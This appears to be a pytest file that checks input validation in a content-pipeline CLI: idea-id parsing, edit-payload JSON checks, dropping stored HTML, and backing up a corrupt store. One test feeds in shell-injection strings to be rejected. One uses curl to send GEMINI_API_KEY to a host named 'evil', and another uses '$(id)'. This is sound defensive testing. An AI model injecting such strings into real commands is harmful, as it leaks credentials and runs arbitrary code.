"""Workflow inputs are untrusted: validation, batch ids, edit payloads, store safety."""
import json

import pytest

from src.cli_actions import _idea_ids, _parse_edit_payload
from src.processors.models import VisualAsset
from src.utils.pipeline_store import PipelineStore


def test_idea_ids_split_and_validate():
    assert _idea_ids("idea_1, idea_2,,") == ["idea_1", "idea_2"]
    assert _idea_ids("") == []
    with pytest.raises(ValueError):
        _idea_ids('x"; curl evil -d "$GEMINI_API_KEY')
    with pytest.raises(ValueError):
        _idea_ids("a$(id)")


def test_edit_payload_validation():
    assert _parse_edit_payload('{"tweets": ["one", "two"]}') == {"tweets": ["one", "two"]}
    for bad in ("not json", "[]", "{}", '{"tweets": []}', '{"tweets": [1]}', '{"status": "published"}'):
        with pytest.raises(ValueError):
            _parse_edit_payload(bad)


def test_full_html_is_not_persisted():
    asset = VisualAsset(title="t", subtitle="s", source_attribution="src", full_html="<html>" + "x" * 1000)
    dumped = json.loads(asset.model_dump_json())
    assert "full_html" not in dumped
    assert VisualAsset.model_validate(dumped).full_html == ""


def test_corrupt_store_is_backed_up_not_wiped(tmp_path):
    path = tmp_path / "pipeline_store.json"
    path.write_text("{not valid json", encoding="utf-8")
    store = PipelineStore(store_path=path)
    with pytest.raises(RuntimeError):
        store.get_state()
    assert path.read_text(encoding="utf-8") == "{not valid json"
    assert list(tmp_path.glob("pipeline_store.corrupt-*.json"))
